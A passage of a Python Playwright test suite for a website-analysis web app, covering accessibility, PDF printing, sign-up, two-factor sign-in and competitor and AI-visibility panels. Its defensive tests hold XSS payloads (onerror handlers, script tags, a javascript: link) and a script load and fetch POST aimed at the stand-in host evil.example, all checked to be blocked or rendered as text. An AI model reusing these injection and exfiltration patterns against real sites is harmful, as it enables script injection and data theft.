        {'id': 2, 'analyzedAt': '2026-03-05T10:00:00', 'loadTime': 1.1, 'seoScore': 82, 'geoScore': 61,
         'pagespeedScore': 70, 'reportId': None}])
    label = page.get_attribute('.history-chart', 'aria-label')
    assert '2 runs' in label and 'SEO 82' in label and 'GEO 61' in label and 'PageSpeed 70' in label
    assert 'All values are listed below' in label
    assert '80' in page.inner_text('.history-list')  # and the values really are listed as text


def test_tracked_list_buttons_say_which_url_they_act_on(page):
    stub_json(page, '**/tracked', [{'id': 5, 'url': 'https://tracked.example', 'frequency': 'daily',
                                    'webhookUrl': None, 'lastRunAt': None, 'lastStatus': None,
                                    'lastError': None, 'scoreHistory': []}])
    page.reload()
    page.click('#tab-dashboard')
    page.wait_for_selector('text=tracked.example')
    names = page.evaluate("[...document.querySelectorAll('#trackedList button')].map(b => b.getAttribute('aria-label'))")
    assert names == ['Run now: https://tracked.example', 'Untrack https://tracked.example']
    visible = page.evaluate("[...document.querySelectorAll('#trackedList .tracked-actions button')].map(b => b.textContent.trim())")
    assert all(label.startswith(text) for label, text in zip(names, visible, strict=True))   # the name contains what is on the button


def test_the_conversation_is_a_live_log(page):
    log = page.locator('#chatMessages')
    assert log.get_attribute('role') == 'log' and log.get_attribute('aria-label') == 'Conversation'


def test_copying_the_link_is_announced(page):
    stub_queue(page)
    submit_analysis(page)
    page.context.grant_permissions(['clipboard-read', 'clipboard-write'])
    page.click('text=Copy link')
    wait_announced(page, 'Link copied')


def test_the_page_has_one_main_landmark_and_one_h1(page):
    assert page.locator('main').count() == 1 and page.locator('h1').count() == 1
    assert page.get_attribute('html', 'lang')


# ---- printing and saving as PDF

BIG_REPORT = {**FULL_RESULT, 'url': 'https://example.com',
              'seo': {'score': 82, 'checks': [check('fail', f'SEO fail {i}', 'Detail text that goes on. ' * 3) for i in range(3)]
                      + [check('warn', f'SEO warn {i}', 'Detail text. ' * 5) for i in range(4)]
                      + [check('pass', f'SEO pass {i}', 'All good here.') for i in range(8)]},
              'geo': {'score': 64, 'checks': [check('pass', f'GEO pass {i}', 'Fine.') for i in range(6)]},
              'recommendations': [{'priority': i, 'issue': f'Issue number {i}', 'impact': 'Impact text ' * 6,
                                   'fix': 'Fix text ' * 8} for i in range(1, 7)]}


def pdf_text(page):
    import io

    from pypdf import PdfReader
    reader = PdfReader(io.BytesIO(page.pdf(format='A4')))  # backgrounds off, as in a browser's default print
    return reader, '\n'.join(p.extract_text() for p in reader.pages)


@pytest.mark.parametrize('scheme', ['light', 'dark'])
def test_printed_results_are_readable_whatever_the_screen_theme(page, scheme):
    """Browsers print without backgrounds, so the dark theme must switch to dark-on-white."""
    run_analysis(page, BIG_REPORT)
    if scheme == 'dark':
        page.click('[data-theme-toggle]')
    page.emulate_media(media='print')
    assert violations(page) == []  # includes colour contrast of every visible piece of text


def test_print_hides_the_controls_and_keeps_the_report(page):
    stub_queue(page)
    submit_analysis(page)
    page.emulate_media(media='print')
    for hidden in ('.tabs', '#myForm', '.report-toolbar', '.feature-strip', '.quick-picks'):
        assert not page.is_visible(hidden), hidden
    assert page.is_visible('.result-summary') and page.is_visible('.print-only')


def test_print_states_when_and_where_the_report_came_from(page):
    stub_queue(page)
    submit_analysis(page)
    meta = page.evaluate("document.querySelector('.print-only').textContent")  # hidden on screen, so read it directly
    assert meta.startswith('Printed ') and meta.endswith('/r/abc123')


def test_closed_check_groups_are_still_on_paper(page):
    run_analysis(page, BIG_REPORT)
    assert page.locator('#result details.check-group-pass').first.get_attribute('open') is None  # closed on screen
    page.emulate_media(media='print')
    assert page.locator('#result .check-group-pass .check-card').first.is_visible()


def test_the_pdf_contains_the_whole_report_and_none_of_the_controls(page):
    run_analysis(page, BIG_REPORT)
    reader, text = pdf_text(page)
    for expected in ('https://example.com', 'Needs work', 'Needs attention', 'SEO fail 0', 'SEO pass 7',
                     'GEO pass 5', 'Issue number 6', 'Time to first byte', 'Printed '):
        assert expected in text, expected
    for control in ('Copy link', 'Download JSON', 'Save as PDF', 'Sign out', 'Classic SEO checks', 'Ask AI'):
        assert control not in text, control
    assert 1 <= len(reader.pages) <= 4


def test_the_pdf_never_cuts_a_check_card_across_pages(page):
    run_analysis(page, BIG_REPORT)
    reader, _ = pdf_text(page)
    for number, pdf_page in enumerate(reader.pages, start=1):
        text = pdf_page.extract_text()
        # every card's label and its detail line land on the same page
        for label in ('SEO fail 0', 'SEO warn 0', 'SEO pass 0'):
            if label in text:
                assert {'SEO fail 0': 'Detail text that goes on.', 'SEO warn 0': 'Detail text.',
                        'SEO pass 0': 'All good here.'}[label] in text, f'{label} was split from its detail (page {number})'


def test_the_compare_pdf_keeps_badge_labels_whole_and_hides_the_instructions(page):
    run_compare(page, [entry('https://a.example', 90, 40), entry('https://b.example', 70, 80),
                       {'url': LONG_URL, 'error': 'The site did not respond in time.'}], summary='- one\n- two')
    _, text = pdf_text(page)
    assert 'PAGESPEED' in text.upper().replace(' ', '') and 'PAGES PEED' not in text.upper()
    assert 'Enter 2-4 URLs' not in text
    assert 'https://a.example' in text and 'AI comparison' in text


def test_a_shared_link_shows_how_long_it_will_work(page, base_url):
    stub_json(page, '**/reports/abc123', {'jobId': 1, 'reportId': 'abc123', 'type': 'analyze', 'status': 'done',
                                          'expiresAt': '2026-11-06T10:00:00', 'result': {**FULL_RESULT, 'url': 'https://x.example'}})
    page.goto(f'{base_url}/r/abc123')
    page.wait_for_selector('#result .result-summary')
    assert 'This link works until' in page.inner_text('.report-toolbar') and '2026' in page.inner_text('.report-toolbar')


def test_a_fresh_analysis_also_shows_the_expiry(page):
    stub_json(page, '**/analyze', {'jobId': 1, 'reportId': 'abc123', 'status': 'queued'}, 202)
    stub_json(page, '**/jobs/1', {'jobId': 1, 'status': 'done', 'expiresAt': '2026-11-06T10:00:00', 'result': FULL_RESULT})
    submit_analysis(page)
    assert 'This link works until' in page.inner_text('.report-toolbar')


# ---- the Content-Security-Policy really blocks what it should

def wait_for_violation(page, directive, blocked=''):
    """Wait until the browser has reported the expected CSP violation, then return it.

    Violations arrive asynchronously through an exposed function, so a fixed sleep either wastes time or
    races: a report landing after the test cleared the list would fail the fixture's teardown instead.
    """
    for _ in range(100):  # up to 5 s; waiting through Playwright keeps its events flowing
        for v in page.csp_violations:
            if directive in v and blocked in v:
                return v
        page.wait_for_timeout(50)
    raise AssertionError(f'no {directive} violation was reported; got {page.csp_violations}')


def test_an_injected_inline_script_does_not_run(page):
    page.evaluate("""() => {
        const script = document.createElement('script');
        script.textContent = 'window.__pwned = true';
        document.body.appendChild(script);
    }""")
    wait_for_violation(page, 'script-src')
    assert page.evaluate('window.__pwned') is None
    page.csp_violations.clear()  # expected here; the fixture would otherwise fail the test


def test_an_injected_inline_event_handler_does_not_run(page):
    page.evaluate("""() => {
        const img = document.createElement('img');
        img.setAttribute('onerror', 'window.__pwned = true');
        img.src = 'x';
        document.body.appendChild(img);
    }""")
    wait_for_violation(page, 'script-src')
    assert page.evaluate('window.__pwned') is None
    page.csp_violations.clear()


def test_a_script_from_another_site_is_not_loaded(page):
    page.evaluate("""() => {
        const script = document.createElement('script');
        script.src = 'https://evil.example/steal.js';
        document.body.appendChild(script);
    }""")
    wait_for_violation(page, 'script-src', 'evil.example')
    page.csp_violations.clear()


def test_the_page_cannot_send_data_to_another_site(page):
    result = page.evaluate("""() => fetch('https://evil.example/collect', {method: 'POST', body: 'x'})
        .then(() => 'sent', () => 'blocked')""")
    assert result == 'blocked'
    wait_for_violation(page, 'connect-src')  # the browser reports it just after the request fails
    page.csp_violations.clear()


def test_the_app_cannot_be_framed_by_another_page(page, base_url):
    page.goto('about:blank')
    page.set_content(f'<iframe id="victim" src="{base_url}/login" width="400" height="300"></iframe>')
    page.wait_for_timeout(800)
    framed = [f for f in page.frames if f != page.main_frame]
    assert framed, 'the iframe did not even attempt to load'
    assert not framed[0].query_selector('#password'), 'the login form rendered inside a foreign frame'



# ---- open sign-up

@pytest.fixture
def signup_server(app_ctx, base_url, monkeypatch, request):
    let_the_page_finish_loading(request)
    sent = []
    monkeypatch.setattr(app_ctx.config, 'OPEN_SIGNUP', True)
    monkeypatch.setenv('SMTP_HOST', 'smtp.test')
    monkeypatch.setattr(app_ctx.mail, 'send', lambda to, subject, body, **kw: sent.append(body))
    return type('SignupServer', (), {'url': base_url, 'sent': sent})


def test_sign_up_pages_have_no_axe_violations(page, signup_server):
    page.goto(f'{signup_server.url}/signup')
    assert violations(page) == []


def test_signing_up_through_the_form_and_the_emailed_link_opens_the_app(page, signup_server):
    page.goto(f'{signup_server.url}/login')
    page.click('text=Create an account')
    page.fill('#email', 'newcomer@example.com')
    page.fill('#password', PASSWORD)
    page.fill('#confirm', PASSWORD)
    page.check('input[name=agree]')
    page.click('button[type=submit]')
    page.wait_for_selector('text=was just sent')
    assert violations(page) == []
    link = signup_server.sent[0].split('\n\n')[1].strip()
    page.goto(link)
    assert violations(page) == []
    page.click('button[type=submit]')
    page.wait_for_selector('#tab-analyze')  # signed in and looking at the app
    assert page.url.rstrip('/') == signup_server.url.rstrip('/')


# ---- deleting your own account

def test_deleting_the_account_through_the_form_signs_out_and_says_so(page, locked_server, app_ctx):
    app_ctx.create_user('other@example.com', PASSWORD)  # the last account cannot be deleted
    page.goto(locked_server + '/login')
    sign_in_through_the_form(page)
    page.click(f'text={EMAIL}')
    page.wait_for_selector('#delete-password')
    page.fill('#delete-password', PASSWORD)
    page.check('input[type=checkbox]')
    page.click('text=Delete my account')
    page.wait_for_url('**/login?deleted=1')
    assert 'were deleted' in page.inner_text('[role=status]')
    assert violations(page) == []
    assert [u.email for u in app_ctx.User.query] == ['other@example.com']


# ---- dark only

def background_sum(page):
    return page.evaluate(r"getComputedStyle(document.body).backgroundColor.match(/\d+/g).slice(0, 3).map(Number).reduce((a, b) => a + b)")


@pytest.mark.parametrize('path', ['/', '/login'])
def test_pages_are_light_by_default_and_ignore_a_dark_system_setting(page, base_url, app_ctx, request, path):
    """Ink on white is the default. Midnight slate is something you switch on, not something the system setting decides."""
    let_the_page_finish_loading(request)
    app_ctx.create_user(EMAIL, PASSWORD)
    page.emulate_media(color_scheme='dark')
    page.goto(base_url + path)
    page.wait_for_load_state()
    assert background_sum(page) > 700, f'{path} is not light by default'
    assert page.evaluate("document.documentElement.dataset.theme") is None
    assert violations(page) == []


@pytest.mark.parametrize('path', ['/', '/login', '/privacy'])
def test_the_dark_theme_is_a_switch_that_is_remembered_and_passes_axe(page, base_url, app_ctx, request, path):
    let_the_page_finish_loading(request)
    app_ctx.create_user(EMAIL, PASSWORD)
    page.goto(base_url + path)
    toggle = page.locator('[data-theme-toggle]').first
    assert toggle.get_attribute('aria-checked') == 'false'
    toggle.click()
    assert toggle.get_attribute('aria-checked') == 'true' and background_sum(page) < 150
    assert page.evaluate("localStorage.getItem('wpa.theme')") == 'dark'
    assert violations(page) == []
    page.reload()
    assert page.evaluate("document.documentElement.dataset.theme") == 'dark' and background_sum(page) < 150
    page.locator('[data-theme-toggle]').first.click()
    assert background_sum(page) > 700 and page.evaluate("document.documentElement.dataset.theme") is None


def test_a_report_has_no_axe_violations_in_the_dark_theme(page):
    page.click('[data-theme-toggle]')
    run_analysis(page, A11Y_RESULT)
    assert violations(page) == []


def test_printing_is_always_light_even_in_the_dark_theme(page):
    page.click('[data-theme-toggle]')
    page.emulate_media(media='print')
    assert background_sum(page) > 700


# ---- devices and two-factor sign-in

def test_security_page_has_no_axe_violations(page, locked_server):
    page.goto(locked_server + '/login')
    sign_in_through_the_form(page)
    page.goto(locked_server + '/account/security')
    assert 'This device' in page.inner_text('main')
    assert violations(page) == []


def test_two_factor_can_be_set_up_and_then_asked_for_at_sign_in(page, locked_server, app_ctx):
    import totp
    page.goto(locked_server + '/login')
    sign_in_through_the_form(page)
    page.goto(locked_server + '/account/security')
    page.fill('#start-password', PASSWORD)
    page.click('text=Set up two-factor sign-in')
    page.wait_for_selector('#setup-key')
    assert violations(page) == []
    secret = page.inner_text('#setup-key').replace(' ', '')
    page.fill('#setup-code', totp.code_now(secret))
    page.click('text=Turn on two-factor sign-in')
    page.wait_for_selector('.codes')
    assert page.locator('.codes li').count() == 8 and violations(page) == []
    recovery_code = page.inner_text('.codes li >> nth=0')
    page.click('text=I have saved them')
    assert 'Two-factor sign-in' in page.inner_text('main') and violations(page) == []

    page.goto(locked_server + '/account')
    page.click('text=Sign out')
    page.wait_for_url('**/login')
    sign_in_through_the_form(page)  # the password alone gets as far as the code page
    page.wait_for_selector('#code')
    assert page.url.endswith('/login/2fa') and violations(page) == []
    page.fill('#code', 'wrong')
    page.click('button[type=submit]')
    assert 'not right' in page.inner_text('[role=alert]')
    page.fill('#code', recovery_code)
    page.click('button[type=submit]')
    page.wait_for_selector('#tab-analyze')  # signed in


# ---- the landing page

def test_landing_page_has_no_axe_violations(page, locked_server):
    page.goto(locked_server)
    assert page.locator('h1').count() == 1 and not page.is_visible('#myForm')
    assert violations(page) == []


@pytest.mark.parametrize('width', [320, 390, 768, 1280])
def test_landing_page_does_not_scroll_sideways_at_any_width(page, locked_server, width):
    page.set_viewport_size({'width': width, 'height': 800})
    page.goto(locked_server)
    assert not has_horizontal_scroll(page)


def test_landing_page_buttons_lead_to_sign_in_and_sign_up(page, locked_server, app_ctx, monkeypatch):
    monkeypatch.setattr(app_ctx.config, 'OPEN_SIGNUP', True)
    monkeypatch.setenv('SMTP_HOST', 'smtp.test')
    page.goto(locked_server)
    page.click('.hero .btn >> text=Create an account')
    page.wait_for_url('**/signup')
    page.go_back()
    page.click('.hero .btn.secondary')
    page.wait_for_url('**/login')


def test_landing_page_is_keyboard_friendly(page, locked_server):
    page.goto(locked_server)
    page.keyboard.press('Tab')
    assert page.evaluate("document.activeElement.className") == 'skip'
    page.keyboard.press('Enter')
    assert page.evaluate("location.hash") == '#main'


def test_signing_in_from_the_landing_page_lands_in_the_analyzer(page, locked_server):
    page.goto(locked_server)
    page.click('.hero .btn')
    page.wait_for_url('**/login')
    sign_in_through_the_form(page)
    page.wait_for_selector('#tab-analyze')
    assert page.url.rstrip('/') == locked_server.rstrip('/')



# ---- the landing page: the demo, fonts, and the paths without scripts or motion

def wait_demo(page, state, timeout=25000):
    page.wait_for_function("state => document.querySelector('.demo-window').dataset.demo === state", arg=state,
                           timeout=timeout)


def show_demo(page):
    page.evaluate("document.querySelector('.demo-window').scrollIntoView({block: 'center'})")


def test_landing_demo_plays_through_to_the_finished_report(page, locked_server):
    page.goto(locked_server)
    show_demo(page)
    wait_demo(page, 'running')
    assert page.inner_text('#demo-url') == 'https://example.com' and page.is_visible('.stage')
    assert not page.is_visible('.results .check')  # still a skeleton while it works
    wait_demo(page, 'done')
    page.wait_for_function("() => document.querySelector('.score-card b').textContent === '82'")
    assert page.is_visible('.results .check') and not page.is_visible('.stage')
    page.wait_for_timeout(1500)  # the marker finishes sliding
    where = page.evaluate("""() => { const bar = document.querySelector('.score-card .meter-bar'); const marker = bar.querySelector('i');
        return (marker.getBoundingClientRect().left + 2 - bar.getBoundingClientRect().left) / bar.getBoundingClientRect().width * 100; }""")
    assert abs(where - 82) < 2  # the marker sits at the score


def test_landing_demo_has_no_axe_violations_while_it_runs_and_once_finished(page, locked_server):
    page.goto(locked_server)
    show_demo(page)
    wait_demo(page, 'running')
    assert violations(page) == []
    wait_demo(page, 'done')
    page.wait_for_timeout(1800)
    assert violations(page) == []


def test_landing_demo_can_be_replayed(page, locked_server):
    page.goto(locked_server)
    show_demo(page)
    wait_demo(page, 'done')
    page.click('.replay')
    wait_demo(page, 'typing')
    wait_demo(page, 'done')
    assert page.inner_text('#demo-url') == 'https://example.com'


def test_landing_demo_is_a_complete_report_without_scripts(browser, locked_server):
    context = browser.new_context(java_script_enabled=False)
    page = context.new_page()
    page.goto(locked_server)
    assert page.is_visible('.results') and page.is_visible('.results .check.fail')
    assert page.inner_text('.score-card b') == '82' and 'LCP' in page.inner_text('.vitals')
    assert 'js' not in (page.get_attribute('html', 'class') or '')
    context.close()


def test_landing_shows_the_finished_report_at_once_when_motion_is_reduced(browser, locked_server):
    context = browser.new_context(reduced_motion='reduce')
    page = context.new_page()
    page.goto(locked_server)
    wait_demo(page, 'done', timeout=3000)  # no typing, no waiting
    assert page.is_visible('.results .check')
    assert page.evaluate("getComputedStyle(document.querySelector('.demo-window'), '::before').animationName") == 'none'
    assert violations(page) == []
    context.close()


def test_landing_uses_the_sans_and_mono_fonts_it_ships(page, locked_server):
    page.goto(locked_server)
    page.wait_for_function("() => document.fonts.check('1em \"Schibsted Grotesk\"') && document.fonts.check('1em \"IBM Plex Mono\"')")
    heading = page.evaluate("getComputedStyle(document.querySelector('h1')).fontFamily")
    body = page.evaluate("getComputedStyle(document.body).fontFamily")
    code = page.evaluate("getComputedStyle(document.querySelector('pre.code')).fontFamily")
    assert heading.startswith('"Schibsted Grotesk"') and body.startswith('"Schibsted Grotesk"') and code.startswith('"IBM Plex Mono"')


def test_landing_headings_are_bold_sans(page, locked_server):
    page.goto(locked_server)
    for selector in ('h1', '#features-title', '.cell h3', '.step h3', '.faq summary', '.final h2'):
        style = page.evaluate(
            "selector => { const s = getComputedStyle(document.querySelector(selector)); return [s.fontFamily, s.fontWeight]; }",
            selector)
        assert style[0].startswith('"Schibsted Grotesk"') and int(style[1]) >= 700, (selector, style)


def test_landing_faq_opens_and_closes(page, locked_server):
    page.goto(locked_server)
    first = page.locator('.faq details').first
    first.scroll_into_view_if_needed()
    first.locator('summary').click()
    assert first.get_attribute('open') is not None
    first.locator('.answer').wait_for(state='visible')  # it opens with a short animation
    first.locator('summary').click()
    page.wait_for_function("() => !document.querySelector('.faq details').open")


def test_landing_header_gains_a_border_once_the_page_scrolls(page, locked_server):
    page.goto(locked_server)
    assert 'is-stuck' not in page.get_attribute('.site-header', 'class')
    page.mouse.wheel(0, 600)
    page.wait_for_function("() => document.querySelector('.site-header').classList.contains('is-stuck')")


def test_landing_cards_follow_the_pointer(page, locked_server):
    page.goto(locked_server)
    cell = page.locator('.bento .cell').first
    cell.scroll_into_view_if_needed()
    cell.hover(position={'x': 40, 'y': 30})
    page.wait_for_function("() => document.querySelector('.bento .cell').style.getPropertyValue('--mx') !== ''")


def test_landing_header_stays_on_one_line_on_a_phone(page, locked_server):
    page.set_viewport_size({'width': 390, 'height': 800})
    page.goto(locked_server)
    box = page.locator('.nav-cta').bounding_box()
    assert box['height'] < 56 and box['width'] > 60  # "Sign in" on a single line


# ---- the legal pages

@pytest.mark.parametrize('path', ['/privacy', '/terms'])
def test_legal_pages_have_no_axe_violations(page, locked_server, path):
    page.goto(f'{locked_server}{path}')
    assert violations(page) == []


def test_the_sign_up_form_still_has_no_axe_violations_with_the_terms_checkbox(page, signup_server):
    page.goto(f'{signup_server.url}/signup')
    assert violations(page) == []


# ---- copy-ready fixes

SNIPPET_RESULT = {
    **FULL_RESULT,
    'seo': {'score': 50, 'checks': [
        {'id': 'meta_description', 'status': 'fail', 'label': 'Meta description', 'detail': 'Missing meta description.',
         'snippet': {'title': 'A meta description', 'where': 'Inside <head>', 'language': 'html',
                     'code': '<meta name="description" content="<img src=x onerror=window.__pwned=true>">'}},
        check('pass', 'Canonical'),
    ]},
}


def test_a_failed_check_shows_its_copy_ready_fix_as_plain_text(page):
    run_analysis(page, SNIPPET_RESULT)
    details = page.locator('details.fix-snippet')
    assert details.count() == 1
    assert 'Copy-ready fix: A meta description' in details.locator('summary').inner_text()
    details.locator('summary').click()
    assert details.locator('.fix-code').inner_text() == SNIPPET_RESULT['seo']['checks'][0]['snippet']['code']
    assert details.locator('.fix-code img').count() == 0      # shown as text, never parsed as markup
    assert page.evaluate('window.__pwned') is None
    assert 'Inside <head>' in details.locator('.fix-where').inner_text()


def test_the_copy_button_puts_the_snippet_on_the_clipboard(page):
    page.context.grant_permissions(['clipboard-read', 'clipboard-write'])
    run_analysis(page, SNIPPET_RESULT)
    page.locator('details.fix-snippet summary').click()
    page.click('.fix-copy')
    page.wait_for_function("() => document.querySelector('.fix-copy').textContent !== 'Copy'")
    assert page.evaluate('navigator.clipboard.readText()') == SNIPPET_RESULT['seo']['checks'][0]['snippet']['code']


def test_a_result_with_a_fix_has_no_axe_violations(page):
    run_analysis(page, SNIPPET_RESULT)
    page.locator('details.fix-snippet summary').click()
    assert violations(page) == []


def test_checks_that_passed_or_have_no_fix_show_no_copy_section(page):
    run_analysis(page)
    assert page.locator('details.fix-snippet').count() == 0


# ---- impact, effort and evidence on recommendations

RANKED_RESULT = {
    **FULL_RESULT,
    'recommendations': [
        {'priority': 1, 'issue': 'Rewrite the title', 'impact': 'More clicks', 'fix': 'Use 55 characters',
         'impactLevel': 'high', 'effort': 'low', 'evidence': [{'id': 'title', 'label': 'Title tag'},
                                                              {'id': 'lcp', 'label': '<b>Largest</b> Contentful Paint'}]},
        {'priority': 2, 'issue': 'Rebuild the layout', 'impact': 'Faster', 'fix': 'Split the bundle',
         'impactLevel': 'high', 'effort': 'high'},
        {'priority': 3, 'issue': 'An older report item', 'impact': 'i', 'fix': 'f'},
    ],
}


def test_recommendations_show_impact_effort_quick_win_and_evidence(page):
    run_analysis(page, RANKED_RESULT)
    items = page.locator('.recommendation')
    assert items.count() == 3
    first = items.nth(0)
    assert first.locator('.rec-tag').all_inner_texts() == ['Impact: High', 'Effort: Low', 'Quick win']
    assert 'based on' in first.locator('.rec-evidence').inner_text().lower()
    assert 'Title tag, <b>Largest</b> Contentful Paint' in first.locator('.rec-evidence').inner_text()
    assert first.locator('.rec-evidence b').count() == 0                      # evidence is text, never markup
    assert items.nth(1).locator('.rec-tag').all_inner_texts() == ['Impact: High', 'Effort: High']   # no quick win
    assert items.nth(2).locator('.rec-tags').count() == 0 and items.nth(2).locator('.rec-evidence').count() == 0


def test_a_result_with_ranked_recommendations_has_no_axe_violations(page):
    run_analysis(page, RANKED_RESULT)
    assert violations(page) == []


# ---- the digest controls on the Account page

def test_the_account_page_digest_form_has_no_axe_violations_and_saves_a_choice(page, locked_server, monkeypatch):
    monkeypatch.setenv('SMTP_HOST', 'smtp.test')
    page.goto(f'{locked_server}/login')
    sign_in_through_the_form(page)
    page.goto(f'{locked_server}/account')
    assert violations(page) == []
    page.select_option('#digest-frequency', 'weekly')
    page.fill('#digest-webhook', 'https://hooks.slack.com/services/T000/B000/XXXX')
    page.click('text=Save digest')
    page.wait_for_selector('text=Digest saved')
    assert page.input_value('#digest-frequency') == 'weekly'
    assert page.input_value('#digest-webhook') == 'https://hooks.slack.com/services/T000/B000/XXXX'
    assert violations(page) == []
    page.select_option('#digest-frequency', 'weekly')
    page.fill('#digest-webhook', 'https://example.org/not-chat')
    page.click('text=Save digest')
    page.wait_for_selector('text=incoming-webhook')


# ---- competitors under a tracked URL

TRACKED_ROW = [{'id': 5, 'url': 'https://tracked.example', 'frequency': 'daily', 'webhookUrl': None, 'lastRunAt': None,
                'lastStatus': None, 'lastError': None, 'scoreHistory': []}]
COMPARISON = {
    'max': 3, 'you': {'seo': 60, 'geo': 50, 'pagespeed': 70},
    'competitors': [
        {'id': 1, 'url': 'https://ahead.example/page', 'status': 'ok', 'error': None, 'lastRunAt': None,
         'scores': {'seo': 72, 'geo': 50, 'pagespeed': 65}, 'lead': {'seo': 12, 'geo': 0, 'pagespeed': -5},
         'aheadOn': [{'label': 'Title tag', 'you': 'fail', 'them': 'pass'},
                     {'label': '<img src=x onerror=window.__pwned=true>', 'you': 'warn', 'them': 'pass'}]},
        {'id': 2, 'url': 'https://blocked.example/', 'status': 'blocked', 'error': 'The site refused our scanner.',
         'lastRunAt': None, 'scores': None, 'lead': None, 'aheadOn': []},
        {'id': 3, 'url': 'https://new.example/', 'status': None, 'error': None, 'lastRunAt': None, 'scores': None,
         'lead': None, 'aheadOn': []},
    ],
}


def open_competitors(page, comparison=COMPARISON):
    stub_json(page, '**/tracked', TRACKED_ROW)
    stub_json(page, '**/tracked/5/competitors', comparison)
    page.reload()
    page.click('#tab-dashboard')
    page.wait_for_selector('text=tracked.example')
    page.click('details.competitors summary')
    page.wait_for_selector('.competitors-body .tracked-status', state='attached')


def test_the_competitor_table_says_ahead_or_behind_in_words_and_explains_missing_numbers(page):
    open_competitors(page)
    rows = page.locator('.competitor-table tbody tr')
    assert rows.count() == 4
    assert rows.nth(0).inner_text().split('\t')[:4] == ['You', '60', '50', '70']
    assert 'ahead.example' in rows.nth(1).inner_text()
    assert [c.inner_text() for c in rows.nth(1).locator('td').all()[1:4]] == ['72 (12 ahead)', '50 (level)', '65 (5 behind)']
    assert 'Could not analyze it: The site refused our scanner.' in rows.nth(2).inner_text()
    assert 'Not analyzed yet' in rows.nth(3).inner_text()
    assert 'passes where you do not: Title tag,' in page.inner_text('.competitor-ahead')
    assert page.locator('.competitor-ahead img').count() == 0 and page.evaluate('window.__pwned') is None


def test_the_competitor_panel_has_no_axe_violations(page):
    open_competitors(page)
    assert violations(page) == []


def test_adding_a_competitor_posts_the_url_and_reloads_the_panel(page):
    open_competitors(page, {'max': 3, 'you': None, 'competitors': []})
    posted = []
    page.route('**/tracked/5/competitors', lambda route: (
        posted.append(route.request.post_data), route.fulfill(status=201, content_type='application/json', body='{"id": 9}'))
        if route.request.method == 'POST' else route.fulfill(
            content_type='application/json', body=json.dumps({'max': 3, 'you': None, 'competitors': []})))
    assert 'No competitors yet' in page.inner_text('.competitors-body')
    page.fill('#competitor-url-5', 'https://rival.example')
    page.click('text=Add competitor')
    page.wait_for_selector('text=Added.')
    assert json.loads(posted[0]) == {'url': 'https://rival.example'}


def test_a_refused_competitor_shows_the_reason(page):
    open_competitors(page, {'max': 3, 'you': None, 'competitors': []})
    page.route('**/tracked/5/competitors', lambda route: route.fulfill(
        status=400, content_type='application/json', body='{"error": "That competitor is already added."}')
        if route.request.method == 'POST' else route.continue_())
    page.fill('#competitor-url-5', 'https://rival.example')
    page.click('text=Add competitor')
    page.wait_for_selector('text=already added')


def test_removing_a_competitor_calls_delete_for_that_one(page):
    open_competitors(page)
    deleted = []
    page.route('**/tracked/5/competitors/1', lambda route: (
        deleted.append(route.request.method), route.fulfill(content_type='application/json', body='{"deleted": true}')))
    page.click('button[aria-label="Remove ahead.example from the comparison"]')
    page.wait_for_selector('text=Removed.')
    assert deleted == ['DELETE']


def test_a_competitor_that_is_not_the_page_shows_its_numbers_and_says_so(page):
    first = {**COMPARISON['competitors'][0], 'error': 'This looks like <img src=x onerror=window.__pwned=true> nothing.'}
    open_competitors(page, {**COMPARISON, 'competitors': [first]})
    body = page.locator('.competitors-body')
    assert 'This looks like <img' in body.inner_text() and '72' in body.inner_text()
    assert body.locator('img').count() == 0 and page.evaluate('window.__pwned') is None


def test_the_add_form_is_hidden_once_the_maximum_is_reached(page):
    full = {**COMPARISON, 'max': 3}
    open_competitors(page, full)
    assert page.locator('.competitor-form').count() == 0
    open_competitors(page, {**COMPARISON, 'max': 4})
    assert page.locator('.competitor-form').count() == 1


# ---- AI visibility on the dashboard

VIS_BRAND = {
    'id': 7, 'name': 'Acme', 'url': 'https://acme.example/', 'domain': 'acme.example', 'aliases': [], 'enabled': True,
    'running': False, 'failed': False, 'lastRunAt': '2026-12-01T10:00:00',
    'questions': ['What is the best website speed checker?'],
    'history': [{'id': 1, 'answered': 5, 'mentioned': 1}, {'id': 2, 'answered': 4, 'mentioned': 2}],
    'latest': {
        'id': 2, 'createdAt': '2026-12-01T10:00:00', 'asked': 5, 'answered': 4, 'mentioned': 2, 'cited': 1, 'namesChecked': True,
        'recommended': [{'name': '<img src=x onerror=window.__pwned=true>', 'count': 3}], 'criticised': [], 'alsoNamed': [],
        'citedInstead': [{'domain': 'reviews.example', 'count': 2}],
        'answers': [
            {'question': 'What is the best website speed checker?', 'mentioned': True, 'cited': True, 'error': None,
             'model': 'gpt-test', 'others': [], 'answer': 'Try <b>Acme</b> or <script>window.__pwned=true</script> others.',
             'sources': [{'url': 'https://reviews.example/a', 'title': 'A review'},
                         {'url': 'javascript:window.__pwned=true', 'title': 'Sneaky'}]},
            {'question': 'Which tool helps a slow shop?', 'mentioned': False, 'cited': False, 'model': 'gpt-test',
             'answer': None, 'sources': [], 'others': [], 'error': 'The AI service did not answer this question.'},
        ],
    },
}


def vis_payload(brands, **changes):
    return {'enabled': True, 'available': True, 'maxBrands': 3, 'maxQuestions': 5, 'brands': brands, **changes}


def open_visibility(page, payload):
    stub_json(page, '**/visibility', payload)
    page.reload()
    page.click('#tab-visibility')
    page.wait_for_selector('#visibilitySetup, #visibilityList .vis-card', state='attached')
    page.wait_for_selector('#visibilityList >> text=/Acme|No brand tracked yet|OpenAI API key/')


def test_the_visibility_card_shows_the_score_honestly_and_the_receipts_as_text(page):
    open_visibility(page, vis_payload([VIS_BRAND]))
    card = page.locator('.vis-card')
    assert 'Named in 2 of 4 answers (1 of 5 questions got no answer)' in card.inner_text()
    assert 'cited in 1 of them' in card.inner_text() and 'History: 1/5' in card.inner_text()
    assert 'reviews.example (2)' in card.inner_text()
    page.locator('.vis-answer summary').nth(0).click()
    page.locator('.vis-answer summary').nth(1).click()
    first = page.locator('.vis-answer').nth(0)
    assert 'Try <b>Acme</b> or <script>' in first.locator('.vis-text').inner_text()
    assert first.locator('.vis-text b, .vis-text script').count() == 0
    links = first.locator('a')
    assert links.count() == 1 and links.get_attribute('href') == 'https://reviews.example/a'
    assert links.get_attribute('rel') == 'noopener noreferrer' and 'Sneaky' in first.inner_text()   # listed, not linked
    assert 'did not answer this question' in page.locator('.vis-answer').nth(1).inner_text()
    assert page.locator('.vis-card img').count() == 0 and page.evaluate('window.__pwned') is None


def with_own_pages():
    latest = VIS_BRAND['latest']
    first, second = latest['answers']
    return {**VIS_BRAND, 'latest': {
        **latest, 'pagesJudged': 2, 'pagesAnswering': 1, 'answers': [
